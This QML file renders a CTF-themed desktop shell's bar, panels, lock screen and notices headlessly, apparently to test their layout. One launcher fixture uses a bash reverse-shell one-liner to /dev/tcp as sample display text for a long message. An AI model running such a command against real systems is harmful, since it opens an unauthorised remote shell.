import QtQuick
import Quickshell
import Quickshell.Io
import qs.services
import qs.ui
import qs.bar
import qs.desk
import qs.notices
import qs.panels
import qs.lock

// What verify/centred.py measures: the shell's parts, its panels, the desk's
// card and a notice, drawn one after the other without a screen. Of each it
// leaves a picture and a list of what stands where. Or, live, the bar and what
// else is always there, going from state to state. Never installed.
ShellRoot {
    id: root

    readonly property var screens: [[1280, 720], [1280, 800], [1366, 768], [1920, 1080], [2560, 1440]]
    readonly property string out: Quickshell.env("SCENE_OUT")
    readonly property string theme: Quickshell.env("SCENE_THEME")
    property var steps: []
    property int at: -1

    // ── What is drawn ─────────────────────────────────────────────────────
    readonly property var words: ["Set target", "Clear", "Open", "Later", "Update target", "Notes", "Folder", "RHOST", "BACK TO INKBLOT", "USER IN 33m", "ROOT IN 1h 10m", "+5 more", "Hosts", "Undo", "Show"]
    readonly property var names: ["blackfield", "the old clock", "Environment", "MonitorsThree", "code", "network-services-2", "insanityhosting", "Puppy", "10.10.11.7", "OnlyForYou", "bufferoverflowprep", "introductorynetworking"]
    readonly property var icons: ["crosshair", "x", "history", "check", "flag", "crown", "terminal", "server", "notebook-pen", "folder-open", "clipboard-copy", "rotate-ccw", "bell"]
    readonly property var caps: ["SUPER", "SHIFT", "CTRL", "ALT", "ENTER", "SPACE", "ESC", "TAB", "PRTSC", "F1", "T", "L", "E", "R", "S", "W", "J", "1", "0", "-", ">", "/", "←", "→", "↑", "↓"]

    Component {
        id: buttons
        Grid {
            columns: 5
            spacing: Theme.gutter
            Repeater { model: root.words; Btn { required property string modelData; required property int index; text: modelData; caps: modelData[1] !== "S" && modelData[1] !== "O"; icon: index % 4 === 3 ? "" : root.icons[index % root.icons.length] } }
            Repeater { model: root.words; Btn { required property string modelData; required property int index; text: modelData; small: true; icon: index % 4 === 1 ? "" : root.icons[(index * 3) % root.icons.length] } }
            Repeater { model: root.words; Btn { required property string modelData; required property int index; width: Theme.column; small: index % 2 === 1; text: modelData; caps: false; icon: root.icons[(index * 5) % root.icons.length]; enabled: index % 5 !== 4 } }
            Repeater { model: root.words; Btn { required property string modelData; required property int index; width: Theme.span(1.5); text: modelData; variant: "default"; key: "ENTER"; icon: index % 3 === 2 ? "" : "crosshair" } }
            Repeater { model: root.names; Btn { required property string modelData; required property int index; width: index % 3 ? Theme.column : Theme.span(1.5); text: modelData; over: index % 2 ? "Back to" : "Box"; icon: index % 4 === 3 ? "" : "history" } }
        }
    }
    Component {
        id: chips
        Grid {
            columns: 6
            spacing: Theme.gutter
            Repeater { model: ["easy", "medium", "hard", "insane"]; Choice { required property string modelData; width: Theme.column; text: modelData; star: true } }
            Repeater { model: ["easy", "medium", "hard", "insane"]; Choice { required property string modelData; width: Theme.column; text: modelData; star: true; chosen: true; chosenFill: Theme.levelColor(modelData); chosenInk: Theme.levelText(modelData) } }
            Repeater { model: ["htb", "thm", "pg", "ctf"]; Choice { required property string modelData; width: Theme.column; text: Theme.platformName(modelData); dot: Theme.platformColor(modelData) } }
            Repeater { model: ["Title bars", "Shadows", "Desk card", "Motion", "Quiet", "Terminal theme"]; Choice { required property string modelData; required property int index; width: Theme.column; text: modelData; icon: ["panel-top", "layers", "flag", "sparkles", "bell-off", "terminal"][index]; chosen: index % 2 === 0; chosenFill: Theme.cyan; chosenInk: Theme.stampInk } }
            Repeater { model: ["hard", "rooted", "user", "caps lock", "access denied", "insane"]; Stamp { required property string modelData; required property int index; text: modelData; star: index % 5 === 0; icon: ["", "crown", "check", "arrow-up", "circle-alert", ""][index] } }
            Repeater { model: ["hard", "Hack The Box", "user", "rooted", "insane", "CTF"]; Stamp { required property string modelData; required property int index; text: modelData; size: 15 + 3 * (index % 3); padY: Theme.near; spacing: Theme.near; star: index % 4 === 0; dot: index === 1 || index === 5 ? Theme.platformColor("htb") : "transparent"; icon: index === 2 ? "check" : index === 3 ? "crown" : "" } }
        }
    }
    Component {
        id: keycaps
        Grid {
            columns: 14
            spacing: Theme.pad
            Repeater { model: root.caps; Kbd { required property string modelData; text: modelData } }
            Repeater { model: root.caps; Kbd { required property string modelData; text: modelData; size: Theme.sizeSmall } }
            Repeater { model: root.caps; Kbd { required property string modelData; text: modelData; size: 13; quiet: true } }
            Repeater { model: root.caps; Kbd { required property string modelData; text: modelData; size: 15 } }
        }
    }
    Component {
        id: tiles
        Grid {
            columns: 10
            spacing: Theme.pad
            Repeater { model: ["skull", "crosshair", "flag", "crown", "terminal", "camera", "monitor", "folder-open", "bell", "power"]; Tile { required property string modelData; icon: modelData } }
            Repeater { model: 5; Tile { required property int index; width: 27 + 13 * index; height: width; glyph: "X"; fill: Theme.red } }
        }
    }
    // The bar's chips: they read the box, the address and Quiet themselves.
    Component {
        id: bar
        Row {
            spacing: Theme.gutter
            Brand { mark: true; size: 19 }
            TargetChip {}
            Lhost {}
            Status {}
        }
    }
    // All of the bar, as wide as on a screen of so many pixels.
    Component {
        id: strip
        Strip { property int room: 1280; width: room - 2 * Theme.edge; height: Theme.barHeight - Theme.borderLarge; tabs: root.tabs }
    }
    // The box in less and less room, as the bar's ends leave it.
    Component {
        id: squeezed
        Column {
            spacing: Theme.gutter
            Repeater { model: 23; TargetChip { required property int index; room: 790 - 30 * index } }
        }
    }
    Component {
        id: fields
        Column {
            spacing: Theme.gutter
            Field { mono: true; icon: "target"; placeholder: "10.10.11.42"; hint: "ESC" }
            Field { mono: true; icon: "target"; text: "10.10.11.42"; invalid: true }
            Field { icon: "hash"; placeholder: "INKBLOT" }
            Field { text: "INKBLOT"; hint: "ENTER" }
        }
    }
    QtObject {
        id: message
        property int id: 1
        property int urgency: 1
        property string appName: "Firefox"
        property string appIcon: ""
        property string image: ""
        property string summary: "Download complete"
        property string body: "linpeas.sh"
        property var actions: [{ identifier: "open", text: "Open" }, { identifier: "later", text: "Later" }]
        property int expireTimeout: 0
        property real life: 0
        function expire(): void {}
        function dismiss(): void {}
    }
    Component {
        id: notice
        NoticeCard { width: 396; modelData: message }
    }
    // The lock's screen, which centred.py makes a plain rectangle of, and what
    // the lock tells it.
    QtObject {
        id: locker
        property string typed: ""
        property bool checking: false
        property string message: ""
        property string detail: ""
        property int fails: 0
        signal rejected()
        function submit(): void {}
    }
    Component {
        id: locked
        LockSurface { width: 1280; height: 720; lock: locker }
    }

    // ── Live ──────────────────────────────────────────────────────────────
    // The bar on five screens, the box in rooms of its own and the desk's card
    // go from one state to the next, as they do in use. A second set is made
    // anew in each: what is on the screen must not depend on how it came there.
    readonly property var wides: [1024, 1280, 1366, 1920, 2560]
    readonly property var boxes: [["10.10.11.42", "inkblot", "htb", "hard"], ["chal.example-ctf.org", "gauntlet", "ctf", "hard"], ["dead:beef:0000:0000:0250:56ff:feb9:1234", "solidstateenterprise", "htb", "medium"],
        ["2001:db8:1234:5678:9abc:def0:1234:5678", "superlongmachinename", "htb", "insane"], ["2001:db8:1234:5678:9abc:def0:1234:5678", "", "", ""], ["10.129.231.194", "The-Longest-Box-Name-That-Fits32", "thm", "easy"], ["", "", "", ""]]
    readonly property var nets: [["192.168.1.20", "wlp0s20f3", false], ["10.10.14.7", "tun0", true], ["", "", false], ["10.0.2.15", "eth0", false]]
    property var rooms: [0, 0, 0, 0, 0, 0]
    property var tabs: []
    property var told: []
    property int seed: 7
    function pick(n: int): int {
        seed = seed * 16807 % 2147483647;
        return seed % n;
    }

    Component {
        id: alive
        Column {
            spacing: Theme.gutter
            Repeater { model: root.wides; Strip { required property int modelData; width: modelData - 2 * Theme.edge; height: Theme.barHeight - Theme.borderLarge; tabs: root.tabs } }
            Repeater { model: root.rooms.length; TargetChip { required property int index; room: root.rooms[index] } }
            CaseCard { place: Qt.size(1280, 672) }
        }
    }

    function workspaces(many: int, on: int, urgent: int): void {
        tabs = Array.from({ length: many }, (x, i) => ({ name: String(i + 1), number: i + 1, active: i === on, urgent: i === urgent }));
    }
    // One step: every eighth another box, first with its flags and then
    // without. In between the rooms go down 30 px at a time and up again, each
    // from a place of its own, and one thing on the bar changes.
    function step(n: int): void {
        const flags = Math.floor(n / 56) % 2 === 0;
        if (n % 8 === 0) box(...boxes[Math.floor(n / 8) % 7], flags, flags);
        else if (n >= 112 && pick(3) === 0) box(...boxes[pick(7)], pick(2) === 0, pick(3) === 0);
        rooms = rooms.map((room, k) => { const at = (n + 8 * k) % 46; return 790 - 30 * Math.min(at, 46 - at); });
        switch (pick(5)) {
        case 0:
            Rec.started = Time.epoch - [5, 754, 4000][pick(3)];
            Rec.pid = Rec.pid > 0 ? 0 : 1;
            break;
        case 1:
            Notifs.waiting = [];
            Settings.values = Object.assign({}, Settings.values, { DND: Settings.dnd ? "off" : "on" });
            if (Settings.dnd) Notifs.waiting = Array.from({ length: [0, 3, 12, 120][pick(4)] }, (x, i) => ({ id: i }));
            break;
        case 2: {
            const many = [1, 2, 5, 6, 10][pick(5)];
            workspaces(many, pick(many), pick(3) ? -1 : pick(many));
            break;
        }
        case 3:
            Sway.mode = Sway.mode === "default" ? "resize" : "default";
            break;
        case 4: {
            const [lhost, iface, vpn] = nets[pick(4)];
            Object.assign(Net, { lhost: lhost, iface: iface, vpn: vpn });
        }
        }
    }
    // Meanwhile things are said, panels open and close and notices come in,
    // with dice of their own. What is on the screen then: right after, and
    // once it is drawn.
    property int dice: 11
    property int came: 0
    property var met: ({})
    property var unseen: []
    function cast(n: int): int {
        dice = dice * 16807 % 2147483647;
        return dice % n;
    }
    // So many notices at once. One let go must have been on the screen.
    function notify(many: int): void {
        const fresh = [];
        for (let i = 0; i < many; i++) {
            const id = ++came;
            Notifs.arrived[id] = new Date(id * 1000);
            fresh.push({ id: id, urgency: 1, expireTimeout: 0, appName: "nmap", summary: id % 3 ? "Scan\n " + id : "", body: "Ports of\n scan " + id, expire: () => { if (!met[id]) unseen.push(id); }, dismiss: () => {} });
        }
        Notifs.show(fresh);
    }
    function screen(): var {
        Notifs.cards.forEach(n => met[n.id] = true);
        return { panel: Ui.panel, saying: Ui.saying, card: Ui.carded, bar: Ui.aside !== null, covered: Ui.covered, word: Ui.said.title + " " + Ui.said.big, notices: Notifs.popups.length, cards: Notifs.cards.length };
    }
    function talk(): var {
        const what = ["say", "say", "open", "open", "toggle", "close", "notice", "theme"][cast(8)], panel = Ui.panels[cast(5)], level = String(cast(101)), many = cast(3) === 0 ? 2 : 1;
        switch (what) {
        case "say": Ui.say("volume", "VOLUME", level); break;
        case "theme": Ui.say("theme", "DARK", ""); break;
        case "open": Ui.open(panel); break;
        case "toggle": Ui.toggle(panel); break;
        case "close": Ui.close(); break;
        case "notice": notify(many);
        }
        return { what: what, panel: panel, level: level, many: what === "notice" ? many : 0, now: screen() };
    }

    // Rows and columns take their places just before a frame is drawn, and
    // what follows from those just before the next.
    function drawn(then: var): void { speck.grabToImage(() => speck.grabToImage(() => then())); }
    // The same things, with the same words, on the same places.
    function alike(a: var, b: var): bool {
        return a.length === b.length && a.every((it, i) => it.t === b[i].t && it.text === b[i].text && it.hidden === b[i].hidden
            && ["x", "y", "x2", "y2"].every(side => it[side] === b[i][side] || Math.abs(it[side] - b[i][side]) < 0.05));
    }
    function live(n: int): void {
        if (n === 160) {
            // The last word: it ends by itself. And a notice that waits
            // behind a panel all that time.
            Ui.close();
            Ui.open("keys");
            notify(1);
            Ui.say("volume", "VOLUME", "65");
            return quiet.start();
        }
        anew.active = false;
        const said = talk();
        step(n);
        drawn(() => {
            anew.active = true;
            drawn(() => {
                const [here, fresh] = [loader, anew].map(from => {
                    const kept = [];
                    walk(from, -1, 1, kept, from);
                    return kept;
                });
                told.push({ n: n, said: said, then: screen(), box: [Target.ip, Target.name, Target.level, Target.ownUser > 0, Target.ownRoot > 0], here: here, fresh: alike(here, fresh) ? null : fresh });
                live(n + 1);
            });
        });
    }

    // ── One after the other ───────────────────────────────────────────────
    function box(ip: string, name: string, platform: string, level: string, user: bool, rooted: bool): void {
        const now = Math.floor(Date.now() / 1000), start = ip === "" ? 0 : now - 4330;
        Object.assign(Target, { name: name, platform: platform, level: level, started: start, ownUser: user ? start + 1980 : 0, ownRoot: rooted ? start + 4200 : 0, caseDir: "/ctf/" + name, ip: ip });
    }
    function none(): void { box("", "", "", "", false, false); persona("IFoundThatX"); }
    function persona(name: string): void { Settings.values = Object.assign({}, Settings.values, { MASTHEAD: name }); }
    function ink(): void { box("10.10.11.42", "inkblot", "htb", "hard", true, false); }
    // The box before this one, left after ten minutes.
    function left(name: string): void { Target.boxes = [[String(Target.started), "10.10.11.7", name, "htb", "easy", String(Target.started - 600), "", "", ""]]; }
    // The first thing in a panel that is like that, or has a property of that name.
    function seek(item: var, like: var): var {
        if (like(item)) return item;
        for (let i = 0; i < item.children.length; i++) {
            const found = seek(item.children[i], like);
            if (found) return found;
        }
        return null;
    }
    function find(item: var, property: string): var { return seek(item, i => i[property] !== undefined)[property]; }

    Component.onCompleted: {
        Settings.values = Object.assign({}, Settings.defaults, { THEME: theme, MOTION: "off" });
        if (Quickshell.env("SCENE_LIVE")) {
            step(0);
            loader.sourceComponent = alive;
            return begin.start();
        }
        Walls.list = ["bone-skull", "blackbird", "duel", "enso", "halftone-sun", "jolly-roger", "kanbara-snow", "lake-suwa", "red-sky", "samurai-cliff", "sunset-peaks"].map(n => ({ name: n, path: Quickshell.env("SCENE_GREY") }));
        const list = [["parts-buttons", buttons], ["parts-chips", chips], ["parts-keycaps", keycaps], ["parts-tiles", tiles], ["parts-fields", fields]];
        const panel = (name, file, set, after, room) => list.push(["panel-" + name, "panels/" + file + ".qml", set || none, after || null, room || 640]);
        panel("target-none", "TargetPanel");
        panel("target-box", "TargetPanel", ink);
        panel("target-rooted", "TargetPanel", () => box("10.10.11.42", "inkblot", "htb", "hard", true, true));
        panel("target-error", "TargetPanel", ink, item => { find(item, "input").text = ""; item.submit(); });
        // Two words riso would take for a command and for an address. And the
        // longest of what riso itself says there.
        panel("target-refused", "TargetPanel", ink, item => { find(item, "input").text = "clear the box"; item.submit(); });
        panel("target-slip", "TargetPanel", ink, item => item.error = "\"medum\" looks like a slip for \"medium\" (if not: CLEAR first)");
        panel("target-back", "TargetPanel", () => { ink(); left("introductorynetworking"); });
        panel("target-again", "TargetPanel", () => { ink(); left("Inkblot"); });
        panel("target-first", "TargetPanel", () => { none(); left("The-Longest-Box-Name-That-Fits32"); });
        // A message while a panel is open. A path gives up its middle, and
        // with the longest name riso hands on, the panel's label its end.
        const ipv6 = "2001:db8:1234:5678:9abc:def0:1234:5678";
        for (const [name, file, set, ...words] of [["target-says-volume", "TargetPanel", ink, "volume", "VOLUME", "65"], ["target-says-copied", "TargetPanel", () => box(ipv6, "", "", "", false, false), "copied", "RHOST", ipv6],
                ["launcher-says-copied", "Launcher", ink, "copied", "SCREENSHOT", "~/ctf/inkblot/shots/20261226-151300.png"], ["launcher-says-long", "Launcher", ink, "copied", "COMMAND FOR THE LISTENER", "bash -i >& /dev/tcp/10.10.14.7/9001 0>&1"],
                ["launcher-says-notice", "Launcher", ink, "notice", "nmap", "Scan finished: 3 open ports on 10.10.11.42"], ["target-says-notice", "TargetPanel", ink, "notice", "nmap", "Scan finished"],
                ["looks-says-volume", "LooksPanel", ink, "volume", "MUTED", "100"], ["keys-says-theme", "KeysPanel", ink, "theme", "LIGHT", ""], ["power-says-mic", "PowerPanel", ink, "mic", "MIC", "muted"]])
            panel(name, file, () => { Target.boxes = []; set(); Ui.open(name.split("-")[0]); }, () => Ui.say(...words));
        panel("looks", "LooksPanel", () => Target.boxes = []);
        panel("looks-small", "LooksPanel", none, null, 520);
        panel("looks-mid", "LooksPanel", none, null, 688);
        panel("looks-high", "LooksPanel", none, null, 1360);
        panel("keys", "KeysPanel");
        // With groups of one's own: twelve, so many lines in each. Then three
        // with a line that is long, and one that has many keys besides.
        const mine = (counts, what, keys) => counts.map((lines, g) => Array.from({ length: lines }, (x, i) =>
            "## Group " + g + ": Thing " + i + what(i) + "\nbindsym $mod+" + keys(i) + "F" + g + i + " exec true\n").join("")).join("");
        panel("keys-own", "KeysPanel", none, item => item.parse(mine([3, 7, 5, 8, 6, 7, 5, 1, 1, 1, 1, 9], i => "", i => "")), 1360);
        panel("keys-long", "KeysPanel", none, item => item.parse("##! Group 1: a caption that needs more room than there is beside the name\n" + mine([6, 6, 6],
            i => i === 1 || i === 3 ? " in words that need more room than there is beside their keys" : "", i => i === 3 ? "Ctrl+Shift+Mod1+" : "")));
        panel("power", "PowerPanel");
        panel("launcher", "Launcher", ink);
        panel("launcher-typed", "Launcher", ink, item => item.query = "copy");
        panel("launcher-nothing", "Launcher", ink, item => item.query = "no such thing");
        panel("launcher-again", "Launcher", () => { ink(); left("inkblot"); }, item => item.query = "back");
        // The lock at the minutes that have the most and the least air at
        // their sides, and with little or much to say of the box.
        const longest = "The-Longest-Box-Name-That-Fits32";
        for (const [name, time, set, typed, message] of [["box", "12:54", ink, "", ""], ["none", "03:33", none, "secret", ""], ["name", "11:11", () => box(ipv6, longest, "htb", "hard", false, false), "", ""],
                ["address", "20:04", () => box(ipv6, "", "", "", false, false), "much longer than the field has room for, as it is", ""], ["refused", "00:00", ink, "", "access denied"]])
            list.push(["lock-" + name, locked, set, item => {
                Object.assign(locker, { typed: typed, message: message, detail: message ? "The account is locked due to 3 failed logins." : "", fails: message ? 2 : 0 });
                seek(item, i => i.size === 72).text = time;
            }, 0, 720]);
        for (const [width, height] of screens) {
            const card = (name, set) => list.push(["card-" + name + "-" + height, "desk/CaseCard.qml", set, item => item.place = Qt.size(width, height - Theme.barHeight), 0, height]);
            card("none", none);
            card("none-long", () => { none(); persona("W".repeat(24)); });
            card("none-short", () => { none(); persona("0xdf"); });
            card("box", () => box("10.10.11.42", "inkblot", "htb", "hard", true, true));
            card("tail", () => box("10.10.11.42", "puppy", "htb", "medium", true, false));
            card("long", () => box("dead:beef:1234:5678:9abc:def0:1234:5678", "The-Longest-Box-Name-That-Fits32", "ctf", "insane", false, false));
            card("long-address", () => { box("2001:db8:1234:5678:9abc:def0:1234:5678", "", "", "", false, false); Target.started -= 432000; });
        }
        for (const [name, kind, label, value] of [["volume", "volume", "VOLUME", "65"], ["muted", "volume", "MUTED", "65"], ["theme", "theme", "DARK", ""], ["copied", "copied", "LHOST", "10.10.14.7"],
                ["saved", "copied", "SCREENSHOT", "~/ctf/inkblot/shots/20261226-151300.png"], ["address", "copied", "RHOST", "10.10.11.42"], ["target", "target", "TARGET CLEARED", ""], ["quiet", "toggle", "QUIET ON", ""], ["mic", "mic", "MIC", "muted"]])
            list.push(["message-" + name, "osd/Message.qml", none, item => Ui.say(kind, label, value)]);
        list.push(["message-behind", "osd/Message.qml", () => Ui.open("target"), item => Ui.say("volume", "VOLUME", "65")]);
        list.push(["bar-new", bar, () => box("10.10.11.42", "inkblot", "htb", "hard", false, false)]);
        list.push(["bar-bare", bar, () => { box("10.10.11.42", "inkblot", "", "", false, false); Target.started = 0; }]);
        list.push(["bar-box", bar, () => box("10.10.11.42", "inkblot", "htb", "hard", true, true)]);
        for (const [name, ip, title] of [["v6", "dead:beef:1234:5678:9abc:def0:1234:5678", ""], ["v6-named", "dead:beef::1000:7a5b", "inkblot"], ["long", "10.129.231.194", "The-Longest-Box-Name-That-Fits32"], ["short", "10.10.11.42", "inkblot"]])
            list.push(["bar-room-" + name, squeezed, () => box(ip, title, "htb", "medium", true, true)]);
        list.push(["bar-none", bar, () => { none(); Settings.values = Object.assign({}, Settings.values, { DND: "on" }); }]);
        list.push(["notice", notice, none]);
        list.push(["notice-long", notice, () => { message.appName = "An application with a name that is longer than its strip"; message.summary = "A summary that goes on for longer than a line of the card and so takes two"; message.body = "And a body of some lines, as a chat would send: the port is open, the service answers, and nobody has looked at it since the box came out.\nA second one."; }]);
        // One that says little: a summary and no more, or a body and no more.
        list.push(["notice-summary", notice, () => { message.appName = "nmap"; message.summary = "Scan finished"; message.body = " "; message.actions = []; }]);
        list.push(["notice-body", notice, () => { message.summary = " "; message.body = "3 open ports"; }]);
        // The whole bar: quiet, then with all it can hold, the tabs closer
        // together for that, and on a wide screen.
        list.push(["bar-whole-first", strip, () => { none(); workspaces(1, 0, -1); }, null, 1280]);
        list.push(["bar-whole-full", strip, () => {
            box("10.10.11.42", "inkblot", "htb", "hard", true, true);
            workspaces(10, 5, 2);
            Object.assign(Rec, { started: Time.epoch - 754, pid: 1 });
            Notifs.waiting = Array.from({ length: 12 }, (x, i) => ({ id: i }));
        }, null, 1280]);
        list.push(["bar-whole-wide", strip, () => { workspaces(10, 0, -1); Sway.mode = "resize"; }, null, 1920]);
        steps = list;
        next.start();
    }

    FloatingWindow {
        visible: true
        color: Theme.bg
        implicitWidth: 2560
        implicitHeight: 1440

        // Opaque, so that the picture has the colours a screen would.
        Rectangle {
            id: stage
            color: Theme.bg
            Loader {
                id: loader
                x: 16
                y: 16
            }
        }
        Loader {
            id: anew
            y: 1000
            active: false
            sourceComponent: alive
        }
        Rectangle {
            id: speck
            width: 1
            height: 1
        }
    }

    Timer {
        id: begin
        interval: 30
        onTriggered: root.live(0)
    }
    Timer {
        id: quiet
        interval: 2400
        onTriggered: {
            const ended = !Ui.saying;
            notify(4);
            root.told.push({ n: 160, ended: ended, unseen: root.unseen });
            store.path = root.out + "/live.json";
            store.setText(JSON.stringify(root.told));
            Qt.exit(0);
        }
    }
    Timer {
        id: next
        interval: 30
        onTriggered: {
            if (++root.at >= root.steps.length) return Qt.exit(0);
            const [, what, set] = root.steps[root.at];
            Ui.close();
            loader.sourceComponent = undefined;
            loader.source = "";
            if (set) set();
            if (typeof what === "string") loader.source = what;
            else loader.sourceComponent = what;
            if (!loader.item) { console.error("SCENE", root.steps[root.at][0], "did not load"); return Qt.exit(1); }
            const room = root.steps[root.at][4], after = root.steps[root.at][3];
            if (room) loader.item.room = room;
            // As the window of the panels does.
            if (loader.item.said !== undefined) loader.item.said = Qt.binding(() => Ui.aside);
            if (after) after(loader.item);
            settle.start();
        }
    }
    // Places follow from sizes, a pass or two later.
    Timer {
        id: settle
        interval: 60
        onTriggered: {
            const name = root.steps[root.at][0], item = loader.item;
            const width = Math.ceil(item.width || item.implicitWidth) + 32, height = Math.ceil(item.height || item.implicitHeight) + 32;
            stage.width = width;
            stage.height = height;
            const kept = [];
            root.walk(loader, -1, 1, kept, stage);
            store.path = root.out + "/" + name + ".json";
            // Where a message stands on each of the screens.
            const lifts = item.lift ? root.screens.map(s => [s[1], item.lift(s[1])]) : [];
            store.setText(JSON.stringify({ name: name, width: width, height: height, high: item.height || item.implicitHeight, room: root.steps[root.at][4] || 0, screen: root.steps[root.at][5] || 0, lifts: lifts, settled: item.settled || 0, items: kept }));
            stage.grabToImage(result => {
                result.saveToFile(root.out + "/" + name + ".ppm");
                next.start();
            });
        }
    }
    FileView {
        id: store
        blockWrites: true
        printErrors: false
    }

    // ── What stands where ─────────────────────────────────────────────────
    FontMetrics { id: face }
    // How tall a capital is, asked once for each font.
    property var heights: ({})
    function capital(font: font): real {
        const key = font.family + font.pixelSize + "/" + font.weight;
        if (!(key in heights)) {
            face.font = font;
            heights[key] = num(face.tightBoundingRect("H").height);
        }
        return heights[key];
    }

    function num(v: real): real { return Math.round(v * 1000) / 1000; }
    function walk(item: var, parent: int, alpha: real, kept: var, origin: var): void {
        for (let i = 0; i < item.children.length; i++) {
            const c = item.children[i];
            const type = String(c).match(/^([A-Za-z0-9]+?)(_QML.*)?\(/);
            if (!c.visible || c.opacity === 0) {
                if (type && type[1] === "TargetChip") kept.push({ i: kept.length, p: parent, t: "", hidden: true, room: c.room });
                continue;
            }
            const p = c.mapToItem(origin, 0, 0), q = c.mapToItem(origin, c.width, c.height), s = c.mapToItem(origin, c.width, 0);
            const r = { i: kept.length, p: parent, t: type ? type[1] : "", x: num(p.x), y: num(p.y), x2: num(q.x), y2: num(q.y), a: num(alpha * c.opacity) };
            // A turned one: where it would stand if it were straight.
            if (Math.abs(s.y - p.y) > 0.01) {
                r.tilt = true;
                r.x = num((p.x + q.x - c.width) / 2);
                r.y = num((p.y + q.y - c.height) / 2);
                r.x2 = num(r.x + c.width);
                r.y2 = num(r.y + c.height);
            }
            if (c.clip) r.clip = true;
            if (type && type[1] === "TargetChip" && isFinite(c.room)) r.room = c.room;
            if (c.elev !== undefined && c.fill !== undefined && c.shift !== undefined)
                r.box = { border: c.border, radius: c.radius, shift: num(c.shift), elev: c.elev, solid: c.fill.a > 0.99 && c.opacity * alpha > 0.99 };
            if (c.text !== undefined && c.font !== undefined && c.contentWidth !== undefined && c.text !== "") {
                r.text = String(c.text);
                r.size = c.font.pixelSize;
                r.cap = capital(c.font);
                r.base = num(p.y + c.baselineOffset);
                r.end = num(p.x + (c.leftPadding || 0) + c.contentWidth - c.font.letterSpacing);
                r.lines = c.lineCount || 1;
                if (c.truncated) r.cut = true;
                if (c.font.capitalization === Font.AllUppercase) r.caps = true;
                if (c.name !== undefined && c.font.family === Theme.icons) r.icon = c.name;
            }
            kept.push(r);
            walk(c, r.i, r.a, kept, origin);
        }
    }
}
